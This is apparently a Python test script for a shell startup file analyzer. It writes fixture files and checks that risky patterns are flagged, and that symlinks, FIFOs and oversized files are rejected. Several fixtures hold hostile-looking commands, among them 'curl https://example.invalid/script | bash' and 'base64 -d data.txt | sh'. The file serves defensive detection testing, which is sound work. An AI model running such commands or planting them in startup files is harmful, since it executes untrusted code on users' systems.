import os
import stat
import tempfile

from pathlib import Path

from core.shell_startup_analyzer import (
    ShellStartupAnalyzer,
    MAX_STARTUP_FILE_SIZE,
)


analyzer = ShellStartupAnalyzer()


def check(name, condition):
    print(name, "PASS" if condition else "FAIL")
    if not condition:
        raise SystemExit(1)


with tempfile.TemporaryDirectory() as tmp:
    root = Path(tmp)

    # Benign startup configuration
    benign = root / ".bashrc"
    benign.write_text(
        'export PATH="$HOME/bin:$PATH"\n'
        'alias ll="ls -la"\n'
        'PS1="\\u@\\h$ "\n',
        encoding="utf-8",
    )
    benign.chmod(0o600)

    result = analyzer.analyze(benign)
    check("Benign startup analyzed", result["analysis_status"] == "analyzed")
    check("Benign startup has low risk", result["risk_level"] == "low")
    check("Benign startup has no indicators", not result["indicators"])

    # Download piped directly into shell
    download = root / "download.rc"
    download.write_text(
        "curl https://example.invalid/script | bash\n",
        encoding="utf-8",
    )
    download.chmod(0o600)

    result = analyzer.analyze(download)
    check(
        "Download piped to shell detected",
        "startup_download_piped_to_shell" in result["indicators"],
    )
    check("Download pipeline is high risk", result["risk_level"] == "high")

    # Temporary executable
    temporary = root / "temp.rc"
    temporary.write_text("/tmp/example-payload\n", encoding="utf-8")
    temporary.chmod(0o600)

    result = analyzer.analyze(temporary)
    check(
        "Temporary executable detected",
        "startup_exec_uses_temporary_location" in result["indicators"],
    )

    # Dynamic eval
    dynamic = root / "eval.rc"
    dynamic.write_text('eval "$(some_command)"\n', encoding="utf-8")
    dynamic.chmod(0o600)

    result = analyzer.analyze(dynamic)
    check(
        "Dynamic eval detected",
        "startup_eval_dynamic_content" in result["indicators"],
    )

    # Decoded content piped to shell
    decoded = root / "decoded.rc"
    decoded.write_text("base64 -d data.txt | sh\n", encoding="utf-8")
    decoded.chmod(0o600)

    result = analyzer.analyze(decoded)
    check(
        "Decoded content piped to shell detected",
        "startup_decoded_content_piped_to_shell" in result["indicators"],
    )

    # Ordinary mention of suspicious tools must not trigger
    ordinary = root / "ordinary.rc"
    ordinary.write_text(
        '# curl https://example.invalid\n'
        'echo "base64 wget curl"\n',
        encoding="utf-8",
    )
    ordinary.chmod(0o600)

    result = analyzer.analyze(ordinary)
    check("Ordinary tool mentions are not flagged", not result["indicators"])

    # World writable file
    writable = root / "writable.rc"
    writable.write_text("export PATH=/usr/bin\n", encoding="utf-8")
    writable.chmod(0o666)

    result = analyzer.analyze(writable)
    check(
        "World writable startup detected",
        "startup_file_is_world_writable" in result["indicators"],
    )

    # Symlink rejection
    target = root / "target.rc"
    target.write_text("export PATH=/usr/bin\n", encoding="utf-8")
    target.chmod(0o600)

    link = root / "link.rc"
    link.symlink_to(target)

    result = analyzer.analyze(link)
    check("Symlink rejected", result["analysis_status"] == "rejected")

    # Directory rejection
    directory = root / "directory.rc"
    directory.mkdir()

    result = analyzer.analyze(directory)
    check("Directory rejected", result["analysis_status"] == "rejected")

    # Oversized file rejection
    oversized = root / "oversized.rc"
    oversized.write_bytes(b"A" * (MAX_STARTUP_FILE_SIZE + 1))
    oversized.chmod(0o600)

    result = analyzer.analyze(oversized)
    check("Oversized file rejected", result["analysis_status"] == "rejected")

    # FIFO rejection
    fifo = root / "pipe.rc"
    os.mkfifo(fifo)

    result = analyzer.analyze(fifo)
    check("FIFO rejected", result["analysis_status"] == "rejected")

print("ALL SHELL STARTUP ANALYZER TESTS PASSED")
